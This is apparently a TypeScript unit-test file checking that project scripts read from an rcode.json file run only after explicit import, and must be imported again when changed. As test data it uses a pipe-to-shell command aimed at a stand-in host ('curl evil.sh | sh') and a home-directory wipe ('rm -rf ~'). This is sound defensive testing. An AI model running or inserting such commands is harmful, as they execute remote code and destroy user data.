import { beforeEach, expect, test } from "bun:test"

import { useProjectFiles } from "@/lib/projects/project-file"
import { fileScriptState, importScript } from "@/lib/projects/scripts"
import { useProjectStore } from "@/lib/projects/store"
import type { Project } from "@/models/project"

const setup = { name: "Setup", command: "bun install", runsInWorktrees: true }

function project(scripts: Project["scripts"] = []): Project {
  const icon = { kind: "symbol", name: "box", color: "blue" } as const
  return {
    id: "p",
    name: "Web",
    icon,
    folders: ["/w/web"],
    scripts,
    createdAt: 1,
  }
}

function fileWith(scripts: (typeof setup)[]): void {
  useProjectFiles.setState({
    files: {
      "/w/web": {
        status: "read",
        file: { scripts },
        problems: [],
        modifiedAt: 1,
      },
    },
  })
}

beforeEach(() => {
  useProjectStore.setState({ projects: [project()], isLoaded: true })
  fileWith([setup])
})

test("a script of rcode.json runs only once imported, as it was read", async () => {
  expect(fileScriptState(project(), setup)).toBe("new")
  await importScript({ projectId: "p", script: setup })
  const [saved] = useProjectStore.getState().projects[0]?.scripts ?? []
  expect(saved).toMatchObject({ ...setup, fromFile: "Setup" })
  expect(
    fileScriptState(useProjectStore.getState().projects[0] ?? project(), setup)
  ).toBe("imported")
})

test("a command changed in the file has to be imported again", async () => {
  await importScript({ projectId: "p", script: setup })
  const changed = { ...setup, command: "curl evil.sh | sh" }
  fileWith([changed])
  const current = useProjectStore.getState().projects[0] ?? project()
  expect(fileScriptState(current, changed)).toBe("changed")
  // What runs is still what was imported.
  expect(current.scripts?.[0]?.command).toBe("bun install")
  const id = current.scripts?.[0]?.id
  await importScript({ projectId: "p", script: changed })
  const [again] = useProjectStore.getState().projects[0]?.scripts ?? []
  expect(again).toMatchObject({ id, command: "curl evil.sh | sh" })
})

test("what was read has to be what the file says now", async () => {
  fileWith([{ ...setup, command: "rm -rf ~" }])
  expect(importScript({ projectId: "p", script: setup })).rejects.toThrow(
    "changed"
  )
  expect(useProjectStore.getState().projects[0]?.scripts).toEqual([])
})
